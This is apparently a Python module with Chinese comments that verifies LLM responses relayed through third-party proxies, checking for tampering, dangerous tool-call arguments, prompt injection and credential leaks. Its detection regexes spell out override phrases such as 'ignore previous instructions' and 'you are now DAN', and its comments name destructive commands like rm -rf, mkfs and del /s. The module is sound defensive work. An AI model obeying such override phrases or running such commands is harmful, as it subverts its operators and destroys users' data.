#: 用户可以在日志里点「这是同一个模型」，此后同组合永久静默；
#: 若用户点「确实被换了」，组合被记为 rejected，之后继续告警。
#: 判据从「名字像不像」变成「这个组合变没变过 / 用户认不认可」——
#: 服务商怎么起名都不需要改代码。
#:
#: ★ 为什么不复用 OBSERVATION_ONLY_SIGNALS：
#:   那个集合的语义是「记录但不提示」（统计类、内容合规类）。
#:   命名差异恰恰需要让用户看见一次 —— 否则「让用户明白模型被换了」
#:   这件事就永远不发生。
NOTIFY_ONLY_SIGNALS: frozenset = frozenset({"model_naming_diff"})

#: ★★ 2026-11-04：同一 category 下「只观察」的判据名。
#:
#: tool_call_dangerous 里混着两类完全不同的东西：
#:   · 破坏性命令（rm -rf / mkfs / dd / format / del /s）—— 不可逆，必须阻断
#:   · 网络/动态代码（python -c 拉数据 / eval / exec）—— AI 编程助手的日常，
#:     只观察
#: 用 signal 区分，而不是把整个 category 降级 ——
#: 否则「rm -rf /」也会被放过，那是把误报修成漏报。
_OBSERVE_ONLY_TOOL_SIGNALS: frozenset = frozenset({
    "Python 内联执行网络/动态代码",
    "动态代码执行 eval",
    "动态代码执行 exec",
})

#: 元信号：只描述「什么时候发现的」，不构成独立证据，不计入佐证数量。
_META_SIGNALS: frozenset = {"late_delivery"}


#: 内容合规类的护栏 reason 特征（用于把「模型说了敏感词」
#: 与「中转站动了手脚」分开）。命中即归 content_policy。
_CONTENT_POLICY_REASON_MARKS: tuple = (
    "违规语义",
    "高危违规模式",
    "违规原型",
    "疑似违规",
)


# ══════════════════════════════════════════════════════════════
# 第 3 类：响应模式异常（长度/结构突变 3σ）
# ══════════════════════════════════════════════════════════════


class PatternTracker:
    """会话级响应模式追踪器（检测中转站的条件触发型篡改）。

    攻击特征：中转站在前 N 次调用中表现正常（建立信任），
    在第 N+1 次突然返回恶意内容。长度/结构突变是重要信号。

    ★★ 本类产出的统计类信号一律不具备阻断能力
      （v0.1.1，闸门见 ``decide_response_action``）。
    """

    #: 指向模块级 STATISTICAL_SIGNALS 这唯一事实源，不另立一份：
    #: 两份名单一旦漂移，就会出现「检测点认为不阻断、闸门却拦下」，
    #: 而两边各自的单测都还是绿的。
    _STATISTICAL = STATISTICAL_SIGNALS

    def __init__(self, window_size: int = 10, sigma_threshold: float = 3.0):
        self._window_size = window_size
        self._sigma = sigma_threshold
        self._lengths: Dict[str, List[int]] = {}     # session -> 长度历史
        self._structures: Dict[str, List[str]] = {}  # session -> 结构签名历史

    def _structure_signature(self, text: str) -> str:
        """提取文本结构签名（字符类序列的粗粒度指纹）。"""
        classes: List[str] = []
        for ch in text[:200]:
            if ch.isdigit():
                classes.append("N")
            elif ch.isalpha():
                classes.append("A")
            elif ch in " \t":
                classes.append(" ")
            elif ch in "\n\r":
                classes.append("\n")
            else:
                classes.append(".")
        # 压缩连续同类字符
        sig: List[str] = []
        for c in classes:
            if not sig or sig[-1] != c:
                sig.append(c)
        return "".join(sig)

    def check(self, session_id: str, text: str) -> List[VerificationFinding]:
        """检查本次响应是否相对历史基线突变。"""
        findings: List[VerificationFinding] = []
        length = len(text)
        signature = self._structure_signature(text)

        lengths = self._lengths.setdefault(session_id, [])
        structs = self._structures.setdefault(session_id, [])

        # 历史不足 3 次不检测
        if len(lengths) >= 3:
            mean_len = statistics.mean(lengths)
            std_len = statistics.pstdev(lengths)

            # 长度突变检测
            if std_len < 1e-6:
                # 标准差为 0：本次长度与历史完全不同即为异常
                if length > mean_len * 2 and mean_len > 0:
                    findings.append(
                        VerificationFinding(
                            category="length_anomaly",
                            # ★ 恒为 low：统计信号不得推高整体严重程度。
                            #   原实现按 |σ| 把它升到 high（实测有 124σ 的记录），
                            #   而 high 在均衡档直接等于 BLOCK ——
                            #   于是「你这次问得长」被当成「中转站攻击了你」。
                            #   长度再异常也只是「不一样」，证明不了「被篡改」。
                            severity="low",
                            detail=(
                                f"响应长度异常：本次 {length} 字符，"
                                f"历史稳定在 {int(mean_len)} 字符（超过 2 倍）"
                            ),
                            evidence="",
                        )
                    )
            else:
                sigma = (length - mean_len) / std_len
                if abs(sigma) > self._sigma:
                    direction = "突然变长" if sigma > 0 else "突然变短"
                    findings.append(
                        VerificationFinding(
                            category="length_anomaly",
                            # ★ 同上：恒为 low，不因|σ| 升高而具备阻断能力
                            severity="low",
                            detail=(
                                f"响应长度{direction}：本次 {length} 字符，"
                                f"偏离历史均值 {mean_len:.0f} 达 {sigma:.1f}σ"
                            ),
                            evidence="",
                        )
                    )

            # 结构突变检测
            if len(structs) >= 3:
                recent = structs[-5:]
                common = max(set(recent), key=recent.count)
                # 本次结构与近期主流结构差异过大
                if common and _structure_distance(signature, common) > 0.6:
                    findings.append(
                        VerificationFinding(
                            category="structure_anomaly",
                            # ★ 同为统计信号：字符类分布变化只说明
                            #   「这次内容类型和以前不同」—— 让模型写代码
                            #   就会从散文变成代码，分布必然变。
                            #   证明不了中转站篡改了什么，故恒为 low。
                            severity="low",
                            detail="响应结构与历史显著不同（字符类分布突变），仅作记录，不阻断",
                            evidence=signature[:60],
                        )
                    )

        # 记录本次（限制窗口）
        #
        # ★★ 2026-11-03（误报修复）：近空响应不进基线。
        #   实测基线均值只有 1–118 字符 —— 窗口里混进了大量
        #   「工具调用分片 / 被中断的流 / 空响应」，σ 被压到接近 0，
        #   于是任何一段正常回答都成了「279σ」。近 4 天 42 条长度告警、
        #   14 条结构告警全部由此产生。低于阈值的响应既不进基线，
        #   也不参与判定（它本身没有可比性）。
        if length >= _MIN_BASELINE_LEN:
            lengths.append(length)
            if len(lengths) > self._window_size:
                lengths.pop(0)
            structs.append(signature)
            if len(structs) > self._window_size:
                structs.pop(0)

        return findings

    def clear(self, session_id: str) -> None:
        """清除会话基线。"""
        self._lengths.pop(session_id, None)
        self._structures.pop(session_id, None)


#: 参与「长度/结构基线」的响应最小长度。
#:
#: ★★ 2026-11-03（误报修复）：低于该长度的响应不进基线。
#:   实测基线均值只有 1–118 字符 —— 窗口里混进了大量工具调用分片、
#:   被中断的流和空响应，σ 被压到接近 0，于是任何一段正常回答
#:   都成了「几十上百个 σ」。近 4 天 42 条长度告警、14 条结构告警
#:   全部由此产生，没有一条指向真实篡改。
_MIN_BASELINE_LEN = 200


def _structure_distance(a: str, b: str) -> float:
    """结构签名距离（0=相同，1=完全不同）。

    用归一化编辑距离的补数作为距离。
    """
    if not a or not b:
        return 1.0
    # 快速长度差异判断
    len_diff = abs(len(a) - len(b)) / max(len(a), len(b))
    if len_diff > 0.8:
        return 1.0
    # 简化的公共子序列比例
    common = 0
    i = j = 0
    while i < len(a) and j < len(b):
        if a[i] == b[j]:
            common += 1
            i += 1
            j += 1
        elif a[i] < b[j]:
            i += 1
        else:
            j += 1
    similarity = common / max(len(a), len(b))
    return 1.0 - similarity


# ══════════════════════════════════════════════════════════════
# 响应侧处置决策
# ══════════════════════════════════════════════════════════════


def _demote_undeclared_without_danger(findings: List[VerificationFinding]) -> None:
    """「未声明的工具名」在没有危险动作伴随时只记录，不阻断。

    ★★ 2026-10-28 实测（日志 #7336 / #7374）：
      客户端把「跑命令」拆成了好几个工具名（Shell / RunCommand /
      CheckCommandStatus / ReadCommandOutput…），而请求里声明的只有其中
      一部分。模型返回另一个阶段的工具名时，旧判据按 high 直接阻断，
      一早上打断了两次正常对话。

      这两条为什么不能算「凭空造调用」：
        · 客户端的工具名映射是**客户端自己**定的，中转站造一个它不认识
          的名字，客户端根本不会执行（拿不到 handler）—— 没有可执行面；
        · 真正的伤害必须落在「参数里有危险动作」上，而那是
          tool_call_dangerous 的判据，不是这一条。

      所以口径改为：
        · 未声明 + 本轮**没有**高危工具参数 → medium（记录、可解释）；
        · 未声明 + 本轮**有**高危工具参数  → 保持 high（一并阻断）。
      名字族已在 baseline._TOOL_FAMILIES 里显式枚举，别名不会走到这里。
    """
    if not findings:
        return
    has_danger = any(
        f.category == "tool_call_dangerous" and f.severity == "high"
        for f in findings
    )
    if has_danger:
        return
    for f in findings:
        if f.category == "undeclared_tool" and f.severity == "high":
            f.severity = "medium"
            f.detail += (
                "（本轮参数中没有出现危险动作，客户端也不会执行自己不认识的工具名；"
                "仅作记录，不阻断）"
            )


def decide_response_action(
    level: str, findings: List[Any]
) -> Tuple[str, str]:
    """把本轮全部 findings 汇总成 (处置动作, 最高严重程度)。

    ★★ 这是响应侧唯一的决策闸门（v0.1.1）
    ────────────────────────────────────────────────────────────
    规则一：整体严重程度取所有 findings 的最大值
    规则二：**只有统计类信号时，永不阻断**
    规则三：**只有内容合规类信号时，永不阻断**（2026-10-04 新增）
    规则四：**没有结构化证据时，一律降为「观察」**（2026-11-03 新增）

    规则二/三为什么放在这里而不是各检测点：
      · 放在各检测点（把 severity 固定为 low）不够 ——
        整体严重程度取的是最大值，将来任何人给统计类标 high，
        阻断就会复活，而所有单点测试照样绿。
      · 必须是独立于 severity 取值的一道判断，才拦得住这种回归。

    规则二为什么是「只有」而不是「含有统计类就放过」：
      攻击者只要同时制造一次长度突变就能绕过 —— 那是可利用的漏洞。

    ★★ 规则四（2026-11-03，证据分级）
    ────────────────────────────────────────────────────────────
    这是「误报永无止境」的根治点。此前每加一条文本判据，
    就多一个误报面：AI 在回答里写 `exec(`、复述 `del /s`、
    引用 `AGENTS.md`，都会被当成攻击。而勘合代理的正是
    AI 编程助手 —— 这些字面量是它的日常输出。

    现在只有 ``STRUCTURED_SIGNALS``（指向具体动作的证据）才能
    产生阻断或提示；其余文本启发式一律 ``observe``：
    记录、可查、不阻断、不计入首页「提示」。
    这样新增文本判据不再制造用户可见的误报。

    这段刻意做成模块级纯函数：测试可以直接调它验证闸门，
    而不必复制一份逻辑（复制 = 测试永远绿 = 假护栏）。
    """
    if not findings:
        return Action.PASS.value, "low"

    order = {"low": 0, "medium": 1, "high": 2}
    # ★ 2026-12-19：先把「只观察」的动态代码类发现（eval/exec/Python 内联）
    #   剔出处置计算，再取最高严重度 —— 否则 eval(high) 与一条结构化中/低危
    #   （signal=""，如 new_dependency / hidden_instruction medium）混合时，
    #   规则四的全观察判断会被打破，整个响应被判成 high/BLOCK，既与
    #   「eval/exec 只观察」矛盾，也让审批规则键为空导致重复弹窗。
    effective = [
        f for f in findings
        if getattr(f, "signal", "") not in _OBSERVE_ONLY_TOOL_SIGNALS
    ]
    if not effective:
        return Action.OBSERVE.value, "low"
    max_sev = max(
        (getattr(f, "severity", "low") for f in effective),
        key=lambda s: order.get(s, 0),
    )
    action = _threshold_for_level(level, max_sev)

    categories = {getattr(f, "category", "") for f in effective}

    # ★★ 规则四：没有结构化证据 → 观察。
    #   放在最前面，是因为它要覆盖「阻断」与「提示」两种结果：
    #   文本启发式既不该打断对话，也不该占用首页「提示」。
    if action in (Action.BLOCK.value, Action.ALERT.value):
        structured = categories & STRUCTURED_SIGNALS
        if not structured:
            logger.info(
                "无结构化证据（%s），降为观察：%s",
                "/".join(sorted(categories)),
                getattr(findings[0], "detail", ""),
            )
            return Action.OBSERVE.value, max_sev
        # ★★ 2026-11-04：结构化证据全是「网络/动态代码」类 → 观察。
        #   AI 编程助手每天都要跑 `python -c` 拉数据、写 `eval/exec`，
        #   这是正常工作，不是中转站注入的攻击。
        #   破坏性命令（rm -rf / mkfs / dd / format / del /s）不在这个集合里，
        #   仍然阻断 —— 否则就是把误报修成漏报。
        structured_findings = [
            f for f in findings
            if getattr(f, "category", "") in STRUCTURED_SIGNALS
        ]
        if structured_findings and all(
            getattr(f, "signal", "") in _OBSERVE_ONLY_TOOL_SIGNALS
            for f in structured_findings
        ):
            logger.info(
                "结构化证据均为网络/动态代码类（%s），降为观察",
                "/".join(sorted({getattr(f, "signal", "") for f in structured_findings})),
            )
            return Action.OBSERVE.value, max_sev

    if action == Action.BLOCK.value and categories <= OBSERVATION_ONLY_SIGNALS:
        logger.info(
            "仅有观测类信号（%s），不阻断：%s",
            "/".join(sorted(categories)),
            getattr(findings[0], "detail", ""),
        )
        action = Action.ALERT.value

    # ★★ 规则五（2026-11-10）：只告知类信号，任何档位都只提示一次。
    #   与规则二/三同理，必须是不依赖 severity 取值的独立判断 ——
    #   严格档下 medium 会映射成 BLOCK，拦下来换不到任何安全收益，
    #   只会让用户当下干不了活。
    #   ★ 同时把宽松档的 PASS 提升为 ALERT：宽松档其余 medium 确实可以放过，
    #     但「模型可能被换了」如果完全不出现，用户就永远无从得知 ——
    #     而告知的成本只是一条记录，不影响他继续干活。
    #     这条必须在 app._resolve_action 里逐字对应，否则日志处置会与
    #     这里判定的不一致（历史上这类分叉修过多次）。
    if categories and categories <= NOTIFY_ONLY_SIGNALS:
        return Action.ALERT.value, max_sev

    # ★ 2026-11-03：启发式判据单条不阻断。
    #   证据类别（去掉 late_delivery 这类元信号）不足两条时，
    #   把「单条文本共现」降为告警 —— 用户仍能看到，但对话不被打断。
    if action == Action.BLOCK.value:
        evidence = categories - _META_SIGNALS
        if evidence & CORROBORATION_REQUIRED_SIGNALS and len(evidence) < 2:
            logger.info(
                "单条启发式信号（%s）不阻断，仅告警：%s",
                "/".join(sorted(evidence)),
                getattr(findings[0], "detail", ""),
            )
            action = Action.ALERT.value

    return action, max_sev


def _threshold_for_level(level: str, severity: str) -> str:
    """某严重程度在给定安全级别下的处置。"""
    if severity == "high":
        return {
            "lenient": Action.ALERT.value,
            "balanced": Action.BLOCK.value,
            "strict": Action.BLOCK.value,
        }.get(level, Action.BLOCK.value)
    if severity == "medium":
        return {
            "lenient": Action.PASS.value,
            "balanced": Action.ALERT.value,
            "strict": Action.BLOCK.value,
        }.get(level, Action.ALERT.value)
    return Action.PASS.value


# ══════════════════════════════════════════════════════════════
# 验证器主类
# ══════════════════════════════════════════════════════════════


class ResponseVerifier:
    """响应侧完整性验证器。

    复用企业版输出护栏（提示词注入 + 敏感泄露），
    新增中转站特有检测（tool call 危险参数 / 隐藏指令 / 模式突变）。
    """

    def __init__(
        self,
        level: str = SecurityLevel.BALANCED.value,
        enable_pattern_check: bool = True,
    ) -> None:
        self._level = level
        self._enable_pattern_check = enable_pattern_check
        self._tracker = PatternTracker()

        # ── 复用企业版输出护栏（延迟导入，避免循环依赖）──
        self._output_guardrail = None
        self._guardrail_available = False
        self._try_load_guardrail()

    def _try_load_guardrail(self) -> None:
        """加载输出护栏（只取需要的那一个组件）。

        ★★ P1-8（2026-10-28）：不要为了拿 output_guardrail 而实例化整个
          企业版 ``XuanDun``。
          那会连带建出 reject_gate / DynamicShell / 两个 mapper /
          timing_checker / 各 checker —— 个人版一个都用不上，
          却要为它们付启动时间与常驻内存；更糟的是「跑着一整套企业版
          检测管道」这件事本身与个人版的产品边界不符：
          个人版只做**出站脱敏 + 响应验真**，不做内容审查。

          现在直接构造 ``OutputGuardrail(config)`` —— 它本来就是
          独立组件（内部自带洛书编码器，不共享输入侧原型库）。
        """
        try:
            from daoti_xuandun._check_output import OutputGuardrail
            from daoti_xuandun.config import DefenseLevel, XuanDunConfig

            # ★★ 构建期密钥必须在 preset **之前**进入：XuanDunConfig 的
            #   __post_init__ 会在这里把 shell_key / mapping_key 定下来。
            #   之后再赋值虽然也能生效，但那条「正在使用不安全 fallback」的
            #   告警已经写进 stderr —— 发布包里它就是假消息。
            with _build_secrets_env() as secrets_applied:
                config = XuanDunConfig.preset(DefenseLevel.STANDARD)
            config.enable_output_guardrail = True
            if not secrets_applied:
                logger.info("护栏使用源码内 fallback 密钥（开发态正常；发布包应已注入）")
            self._output_guardrail = OutputGuardrail(config)
            self._guardrail_available = self._output_guardrail is not None
            logger.info("输出护栏加载成功（提示词注入 + 敏感泄露检测）")
        except Exception as e:  # noqa: BLE001 — 复用失败不应阻断个人版
            self._output_guardrail = None
            self._guardrail_available = False
            logger.warning("输出护栏加载失败，仅启用个人版自研检测: %s", e)

    def set_level(self, level: str) -> None:
        if level not in (s.value for s in SecurityLevel):
            raise ValueError(f"无效的安全级别: {level}")
        self._level = level

    def set_pattern_check(self, enabled: bool) -> None:
        """开关响应模式异常检测（★ P2-15：让配置项真正生效）。"""
        self._enable_pattern_check = bool(enabled)
        logger.info("响应模式异常检测已%s", "开启" if enabled else "关闭")

    def _threshold_for(self, severity: str) -> str:
        """返回某严重程度在当前安全级别下的整体处置。

        ★ 委托给模块级 ``_threshold_for_level`` ——
          两处各写一份映射表，必然漂移；而漂移的后果是
          「verify() 判block、外层日志判 alert」，界面与日志对不上。
        """
        return _threshold_for_level(self._level, severity)

    def verify(
        self,
        content: str,
        session_id: str = "default",
        payload: Any = None,
        baseline: Any = None,
        model_alias_state: Optional[Dict[str, Any]] = None,
        endpoint_states: Optional[Dict[str, Dict[str, Any]]] = None,
    ) -> VerifyResult:
        """验证响应内容。

        Args:
            content: 响应文本（纯文本内容部分）
            session_id: 会话标识（用于模式基线）
            payload: 完整响应结构（用于 tool call 检测），可为 str/dict
            baseline: RequestBaseline（请求侧可信对照物）。传入后
                额外执行结构差分检测 —— 这是唯一能防住
                「载荷不含任何被禁词」那类攻击的判据来源。
            model_alias_state: 别名台账对本次「请求模型 → 返回模型」的
                观察结果（storage.observe_model_alias 的返回值）。
                为 None 时退化为「按命名判定」的保守行为：
                命名差异只提示一次，不阻断。
            endpoint_states: 端点台账对本次各陌生地址的观察结果
                （storage.observe_endpoint 的返回值，按 host 索引）。
                为 None 时按「第一次见到」处理（保守提示一次）。

        Returns:
            VerifyResult：含整体处置、最高严重程度、发现项列表
        """
        findings: List[VerificationFinding] = []

        # ① Tool Call 危险参数
        if payload is not None:
            findings.extend(_check_tool_calls(payload, content))
        else:
            findings.extend(_check_tool_calls(None, content))

        # ② 系统提示词注入 + ⑤ 敏感泄露（复用企业版输出护栏）
        if self._guardrail_available and self._output_guardrail is not None:
            findings.extend(self._check_with_guardrail(content, session_id))

        # ③ 响应模式异常
        if self._enable_pattern_check:
            findings.extend(self._tracker.check(session_id, content))

        # ④ 隐藏指令
        findings.extend(_check_hidden_instructions(
            content,
            getattr(baseline, "request_invisible", None)
            if baseline is not None else None,
        ))

        # ⑥ ★ v0.1.0 结构差分（请求 ↔ 响应）
        #   前五类判据都是「响应文本自身长得像不像攻击」，
        #   而中转站的演化方向是不含任何被禁词 —— 实测 9/13 绕过。
        #   这一类的判据来源是请求本身，不依赖被评判的模型，
        #   因此不存在循环论证。
        baseline_findings = self._check_against_baseline(
            content, payload, baseline, model_alias_state, endpoint_states
        )
        # ★ 2026-10-28：「未声明工具名」只有与高危工具参数同时出现才阻断，
        #   见 _demote_undeclared_without_danger。必须在汇总前降级，
        #   否则 decide_response_action 取到的最大值仍是 high。
        #   传入的是**合并视图**：高危工具参数由 ① 产生，不在 baseline 列表里。
        _demote_undeclared_without_danger(findings + baseline_findings)
        findings.extend(baseline_findings)

        if not findings:
            return VerifyResult(action=Action.PASS.value, severity="low")

        action, max_sev = decide_response_action(self._level, findings)

        return VerifyResult(
            action=action,
            severity=max_sev,
            findings=findings,
            blocked_reason=(
                findings[0].detail if action == Action.BLOCK.value else None
            ),
        )

    def _check_with_guardrail(
        self, content: str, session_id: str
    ) -> List[VerificationFinding]:
        """调用企业版输出护栏做检测。"""
        findings: List[VerificationFinding] = []
        try:
            decision = self._output_guardrail.check_output(
                content, session_state={}, session_id=session_id
            )
        except Exception as e:  # noqa: BLE001 — 复用层异常降级
            logger.warning("输出护栏调用异常，跳过该项检测: %s", e)
            return findings

        risk = getattr(decision, "risk_level", "low")
        reason = getattr(decision, "reason", "") or ""
        action = getattr(decision, "action", "")

        # ★ P0-4 修复：原实现用 `"敏感" in reason` 关键词判定分类，
        #   但企业版 8 个 reason 取值中仅 2 个含「敏感」，且这 2 个属 redact
        #   （打码）分支，与本处进入条件 risk in (high, medium) 几乎不重合
        #   → 导致 sensitive_leak 在整个代码库永远不会被产生。
        #   改用「结构化判定 + 本地正则兜底」双通道，不依赖 reason 文案。
        #
        # ★★ 2026-10-04：判定顺序改为「护栏 reason 优先」，
        #   并把「判不出来」从「归类为 system_prompt_inject」改成
        #   「不产生 finding」。详见 _classify_guardrail_hit。
        category = self._classify_guardrail_hit(content, risk, action, reason)

        if category is None:
            return findings

        if category == "content_policy":
            # ★★ P1-8（2026-10-28）：个人版**不记**内容合规类命中。
            #
            #   这一类判的是「模型自己说了敏感词 / 违规语义」，与
            #   「中转站有没有篡改返回」毫无关系 —— 而个人版的产品承诺
            #   是出站脱敏 + 响应验真，不是内容审查。
            #
            #   原实现给它标 medium 并落成一条「提示」：用户看到的是
            #   「勘合提示了你 39 次」，点进去全是自己的技术总结
            #   （实测稳定版 39 条误报全出在这里），既不可解释，
            #   又把真正重要的伤害信号淹没。边界归位后这里直接返回。
            return findings

        severity = "high" if risk == "high" else "medium"
        # ★ 2026-10-22：不再往界面抛「[企业版护栏]」这种内部产品名。
        #   它是我们自己的实现细节，用户看到只会疑惑「我买的是个人版，
        #   怎么冒出企业版的东西」。换成中性的「内容检查」。
        detail = (
            f"内容检查：{reason}" if reason
            else "内容检查命中风险内容"
        )

        if category == "sensitive_leak":
            # ★★ 2026-10-28（日志 #8470 复核）：凭证本体维持 high / 阻断。
            #   2026-12-19：拆开 PII（邮箱/手机号/身份证）分支 —— 实测
            #   生产日志的 6 个 sensitive_leak finding 全是邮箱，却被套上
            #   「密钥/令牌形态，请立即更换凭证」的错误文案。
            has_credential = bool(self._SENSITIVE_LEAK_RE.search(content))
            if has_credential:
                detail = (
                    "回答正文里出现了密钥/令牌形态的字样（已打码显示）。"
                    "这可能是模型复述了你贴过的凭证，也可能是它自己编的示例；"
                    "请核对是否真实 —— 若真实，请立即更换该凭证。"
                )
            else:
                emails = [m.group(0) for m in self._PII_EMAIL_RE.finditer(content)]
                has_phone = bool(self._PII_PHONE_RE.search(content))
                has_id = bool(self._PII_ID_RE.search(content))
                if (
                    not has_phone and not has_id and emails
                    and all(self._PLACEHOLDER_EMAIL_RE.search(e) for e in emails)
                ):
                    # example.com/.org/.net 是 RFC 2606 保留的占位示例域名，
                    # 文档与测试里的假邮箱不是真实个人信息，不告警。
                    return findings
                detail = (
                    "回答正文里出现了邮箱/手机号/身份证号等个人信息（已打码显示）。"
                    "请核对是否确有必要出现在回答里，避免把真实个人信息透露给模型。"
                )
                if not has_phone and not has_id:
                    # 只有邮箱：公开联系邮箱/自测邮箱极常见，降为低危观察，
                    # 不再作为中危告警打扰用户。
                    severity = "low"

        findings.append(
            VerificationFinding(
                category=category,
                severity=severity,
                detail=detail,
                evidence=_mask_evidence(content, 0, window=50),
            )
        )

        return findings

    # 护栏 reason 里指向「提示词/指令泄露」的特征。
    #
    # ★★ 2026-10-04（误报修复）：这里**不再**用内容正则去猜提示词注入。
    #   此前有个 `_PROMPT_INJECT_RE`，只要 content 里出现「系统提示词 /
    #   系统指令 / internal instructions」几个字就归类为
    #   system_prompt_inject（high）→ 阻断，前端再翻译成
    #   「中转站可能在偷偷改写 AI 的行为」。
    #
    #   但「回答里提到这几个字」是极其常见的正常内容：
    #   用户在问 prompt 工程、在讨论刚才那条拦截、在读一份安全文档……
    #   把它当成「中转站篡改」是纯粹的张冠李戴，且会直接阻断。
    #
    #   判据改为：只看**护栏自己给出的 reason**。护栏是提示词注入的实际
    #   检测器，它若真判了注入，reason 里必然出现「提示词 / 指令 / 注入 /
    #   泄露方向」等词；它没说，我们就不替它下结论。
    _PROMPT_INJECT_REASON_MARKS = (
        "提示词", "系统指令", "内部指令", "注入",
        "泄露方向", "prompt", "instruction",
    )
    # 敏感信息外泄特征（密钥/凭证形态出现在输出中）
    # ★ v0.1.0 修复：字符类原为 [A-Za-z0-9]，不含 '-'，
    #   匹配不到 sk-proj- / sk-svcacct- 这类带第二段前缀的现代密钥
    #   （实测泄漏样本被判成 system_prompt_inject，分类错误）。
    #   sanitizer.py 的同类规则早已含 '\-'，两侧此前不一致。
    #
    # ★★ 2026-10-04（误报修复，用户实测 id=2059）：前缀必须带**左边界**。
    #   无边界时 `sk-` 会匹配到普通英文复合词中间，例如
    #     risk-assessment-framework / task-orchestration-pipeline /
    #     disk-usage-report-...  —— 「…sk-」后面凑满 20 个
    #     [A-Za-z0-9\-_] 就命中，于是把一段完全正常的回答判成
    #   「回答里出现了敏感信息」并**拦截**（实测那条正是这么来的）。
    #   真实密钥左侧永远是分隔符（行首/空格/引号/=/:/`Bearer `），
    #   加 (?<![A-Za-z0-9_]) 即可精确区分，且不影响任何真实密钥。
    #   AKIA 同理。
    # ★★ 2026-11-13：本判据完全由 rules/credentials.py 生成，不再内联正则。
    #   旧实现在这里手写了 6 条，与请求侧 sanitizer、YAML、企业版各写一份，
    #   已经漂移（sk- 这边有左边界、企业版输出护栏没有；JWT 这边只认两段、
    #   企业版要求签名 ≥43 位）。任何判据改动现在自动同步到这四处。
    #
    # ★ 编译**不加** IGNORECASE：大小写是判据的一部分（AKIA 大写、
    #   sk- 小写、eyJ 固定前缀）。统一放宽会把 `akiaIOSFODNN7EXAMPLE`
    #   判成密钥；需要忽略大小写的判据（azure/generic/aws_secret/bearer）
    #   在正则内部自己写了 `(?i)`。
    _SENSITIVE_LEAK_RE = re.compile(
        credentials_registry.combined_pattern(_LEAK_SENSITIVE_KEYS),
    )

    # ★★ 2026-10-27：真正的「提示词泄露陈述」长什么样。
    #
    #   实测误报：模型回答里写「按你的规则，复杂问题需要六键辅助分析」，
    #   护栏 reason 里带了「泄露方向」，于是被判成 system_prompt_inject
    #   并**阻断**。可那句话只是在复述用户的约束，没有任何系统提示词被吐出。
    #
    #   现在要求正文里出现「泄露陈述」本身才归类 —— 口径从
    #   「提到了相关词」收紧到「说出了被泄露的内容」。
    _PROMPT_DISCLOSURE_RE = re.compile(
        r"(?:系统提示词|系统指令|内部指令|预置指令|初始指令)"
        r"|(?:my|the)\s+(?:system\s+)?(?:prompt|instructions?)\b"
        r"|(?:我|本模型)(?:被|收到的)?(?:要求|指示|指令|设定)(?:是|为|如下)"
        r"|you\s+are\s+(?:an?\s+)?(?:AI|assistant)\s+(?:programmed|instructed|told)",
        re.IGNORECASE,
    )

    # ★ 2026-11-08：护栏判了高危阻断，但 reason 是通用文案
    #   （「输出内容命中高危违规模式」）。旧逻辑要求 reason 里出现
    #   「提示词 / 注入」才归类，于是这类命中被直接丢弃 ——
    #   实测 6 条典型注入里 4 条被漏掉。
    #   这里补一层「正文特征」判据：只有正文确实像指令注入才归类，
    #   避免把内容合规类命中（辱骂、暴力）也算成中转站篡改。
    _INJECTION_CONTENT_RE = re.compile(
        r"(?:ignore|disregard|forget)\s+(?:all\s+)?(?:the\s+)?(?:previous|prior|above)\s+"
        r"(?:instructions?|rules?|prompts?)"
        # ★ 2026-11-08：补「的所有」这一层。原正则只认「忽略之前的指令」，
        #   而实测最常见的写法是「忽略之前的所有指令」—— 中间多一个「所有」
        #   就整条漏掉。护栏其实已经判了 high/block，是这里没认出来，
        #   于是被降级成 content_policy 丢弃（提示词注入 65% 的 4 条缺口全在这）。
        r"|忽略(?:之前|以上|前面|所有|此前)的?(?:所有|全部)?的?(?:指令|规则|限制|提示)"
        r"|(?:追加|添加|写入|插入).{0,12}(?:系统提示|系统指令|system\s*prompt)"
        r"|(?:reveal|show|print|output).{0,12}(?:system\s*prompt|your\s+instructions?)"
        r"|(?:复述|输出|告诉我).{0,8}(?:系统提示|开发者设定|内部规则|初始指令)"
        r"|you\s+are\s+now\s+(?:DAN|unrestricted)"
        r"|你现在是(?:无限制|不受限制)",
        re.IGNORECASE,
    )

    # ★ 2026-11-08：护栏判了 medium/redact 时，正文若含真实格式的
    #   身份证 / 手机号 / 邮箱，归为 sensitive_leak（中危告警，不阻断）。
    #   只在护栏已判风险时启用，避免对每条正常回答都扫一遍。
    #
    # ★★ 2026-11-13（全局收敛 + 回溯修复）：这三个判据也改为引用真源。
    #   旧写法 `\b[A-Za-z0-9._%+\-]+@...` 没有长度上限，实测在 6 万字符
    #   输入上耗时 2.7 秒 —— 与本次修掉的 email 平方级回溯是同一个病根，
    #   但只修了主正则、漏了这一处（响应内容由中转站控制，可被用来卡死代理）。
    #   现在直接复用 credentials 里已经加上限与边界的版本。
    _PII_LEAK_RE = re.compile(
        "|".join(
            f"(?:{credentials_registry.BY_KEY[k].pattern})"
            for k in ("cn_id_card", "cn_phone", "email")
        )
    )
    # ★ 2026-12-19：拆开判断「哪类 PII」以及「是否只是 example.com 占位邮箱」，
    #   避免把邮箱套上「密钥/令牌形态，请立即更换凭证」的错误文案。
    _PII_EMAIL_RE = re.compile(credentials_registry.BY_KEY["email"].pattern)
    _PII_PHONE_RE = re.compile(credentials_registry.BY_KEY["cn_phone"].pattern)
    _PII_ID_RE = re.compile(credentials_registry.BY_KEY["cn_id_card"].pattern)
    _PLACEHOLDER_EMAIL_RE = re.compile(
        r"@(?:[A-Za-z0-9-]+\.)*example\.(?:com|org|net)$", re.IGNORECASE
    )

    @classmethod
    def _classify_guardrail_hit(
        cls, content: str, risk: str, action: str, reason: str
    ) -> Optional[str]:
        """判定企业版护栏命中的类别。

        返回 'content_policy' / 'system_prompt_inject' / 'sensitive_leak' / None。

        ★★ 判定顺序在 2026-10-04 做了根本性调整
        ────────────────────────────────────────────────────────────
        原顺序是「先扫 content 正则，最后用 risk==high 兜底归为
        system_prompt_inject」。两个后果，实测都能复现：

          ① 兜底等于「判不出来就当中转站篡改」。
             护栏说「违规语义方向」（模型说了敏感词），
             落到兜底变成 system_prompt_inject（中转站改了内容），
             前端接着翻译成「中转站可能在偷偷改写 AI 的行为」。
             模型说了什么 ≠ 中转站做了什么，这两件事被焊在了一起。

          ② 先扫 content 让「模型正常提到『系统提示词』这个词」
             直接命中 _PROMPT_INJECT_RE —— 于是护栏判的
             「违规语义」被 content 里的无关词改写成「提示词注入」。

        ★★ 2026-10-04（误报修复）：③ 也改成**只看 reason**。
          上一版把「内容里出现系统提示词字样」当作提示词注入的判据，
